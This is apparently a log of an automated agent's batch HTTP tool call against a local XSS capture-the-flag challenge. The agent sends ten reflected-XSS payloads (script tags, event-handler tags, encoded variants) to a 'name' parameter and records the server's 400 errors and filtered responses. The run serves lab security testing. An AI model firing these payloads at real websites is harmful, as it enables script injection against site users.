# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-2
- **Identifier**: waf_alert_setter_bypass_test
- **Call ID**: 3EQrkqQ4srNIAQVUduQpLM5SnlP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32815
concurrent: 5
delay-seconds: 0
https: auto
keyword: alert
max-body-size: 8192
method: GET
paths: |-
    /page?name=<ScRiPt>alert(/XSS/)</ScRiPt>
    /page?name=<img src=x onerror=alert(/XSS/)>
    /page?name=<svg onload=alert(/XSS/)>
    /page?name=<body onload=alert(/XSS/)>
    /page?name=<details open ontoggle=alert(/XSS/)>
    /page?name=<marquee onstart=alert(/XSS/)>
    /page?name=<input onfocus=alert(/XSS/) autofocus>
    /page?name=%3Cscript%3Ealert(%2FXSS%2F)%3C%2Fscript%3E
    /page?name=&#60;script&#62;alert(/XSS/)&#60;/script&#62;
    /page?name=<iframe srcdoc="<script>alert(/XSS/)</script>">
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/10] /page?name=<svg onload=alert(/XSS/)> -> Status: 0, Size: 0 bytes
[info] [5/10] /page?name=<details open ontoggle=alert(/XSS/)> -> Status: 0, Size: 0 bytes
[info] [2/10] /page?name=<img src=x onerror=alert(/XSS/)> -> Status: 0, Size: 0 bytes
[info] [4/10] /page?name=<body onload=alert(/XSS/)> -> Status: 0, Size: 0 bytes
[info] [1/10] /page?name=<ScRiPt>alert(/XSS/)</ScRiPt> -> Status: 200, Size: 811 bytes
[info] [7/10] /page?name=<input onfocus=alert(/XSS/) autofocus> -> Status: 0, Size: 0 bytes
[info] [8/10] /page?name=%3Cscript%3Ealert(%2FXSS%2F)%3C%2Fscript%3E -> Status: 200, Size: 811 bytes
[info] [6/10] /page?name=<marquee onstart=alert(/XSS/)> -> Status: 0, Size: 0 bytes
[info] [10/10] /page?name=<iframe srcdoc="<script>alert(/XSS/)</script>"> -> Status: 0, Size: 0 bytes
[info] [9/10] /page?name=&#60;script&#62;alert(/XSS/)&#60;/script&#62; -> Status: 200, Size: 894 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 10, Filtered: 0, Errors: 0
[info] Request #3: Found keyword 'alert' in response
[info] Request #5: Found keyword 'alert' in response
[info] Request #2: Found keyword 'alert' in response
[info] Request #4: Found keyword 'alert' in response
[info] Request #7: Found keyword 'alert' in response
[info] Request #6: Found keyword 'alert' in response
[info] Request #10: Found keyword 'alert' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1878250922.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 10
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=<svg onload=alert(/XSS/)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;svg onload=alert(/XSS/)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;svg onload=alert(/XSS/)&gt; HTTP/1.1').
                                                                       ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #5 ---
Path: /page?name=<details open ontoggle=alert(/XSS/)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;details open ontoggle=alert(/XSS/)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;details open ontoggle=alert(/XSS/)&gt; HTTP/1.1').
                                                                                  ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #2 ---
Path: /page?name=<img src=x onerror=alert(/XSS/)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;img src=x onerror=alert(/XSS/)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;img src=x onerror=alert(/XSS/)&gt; HTTP/1.1').
                                                                              ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
Path: /page?name=<body onload=alert(/XSS/)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;body onload=alert(/XSS/)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;body onload=alert(/XSS/)&gt; HTTP/1.1').
                                                                        ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #1 ---
Path: /page?name=<ScRiPt>alert(/XSS/)</ScRiPt>
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:16:19 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #7 ---
Path: /page?name=<input onfocus=alert(/XSS/) autofocus>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;input onfocus=alert(/XSS/) autofocus&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;input onfocus=alert(/XSS/) autofocus&gt; HTTP/1.1').
                                                                          ^~~~~~                                
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #8 ---
Path: /page?name=%3Cscript%3Ealert(%2FXSS%2F)%3C%2Fscript%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:16:19 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=<marquee onstart=alert(/XSS/)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;marquee onstart=alert(/XSS/)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;marquee onstart=alert(/XSS/)&gt; HTTP/1.1').
                                                                            ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #10 ---
Path: /page?name=<iframe srcdoc="<script>alert(/XSS/)</script>">
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;iframe srcdoc="&lt;script&gt;alert(/XSS/)&lt;/script&gt;"&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;iframe srcdoc="&lt;script&gt;alert(/XSS/)&lt;/script&gt;"&gt; HTTP/1.1').
                                                                                         ^~~~~~                                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #9 ---
Path: /page?name=&#60;script&#62;alert(/XSS/)&#60;/script&#62;
Status: 200
Size: 894 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:16:21 GMT
Content-Length: 894


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name..." >
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=<svg onload=alert(/XSS/)>               0        0         
[info] 5      /page?name=<details open ontoggle=alert(/XSS/)>    0        0         
[info] 2      /page?name=<img src=x onerror=alert(/XSS/)>        0        0         
[info] 4      /page?name=<body onload=alert(/XSS/)>              0        0         
[info] 1      /page?name=<ScRiPt>alert(/XSS/)</ScRiPt>           200      811       
[info] 7      /page?name=<input onfocus=alert(/XSS/) autofo...   0        0         
[info] 8      /page?name=%3Cscript%3Ealert(%2FXSS%2F)%3C%2F...   200      811       
[info] 6      /page?name=<marquee onstart=alert(/XSS/)>          0        0         
[info] 10     /page?name=<iframe srcdoc="<script>alert(/XSS...   0        0         
[info] 9      /page?name=&#60;script&#62;alert(/XSS/)&#60;/...   200      894       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
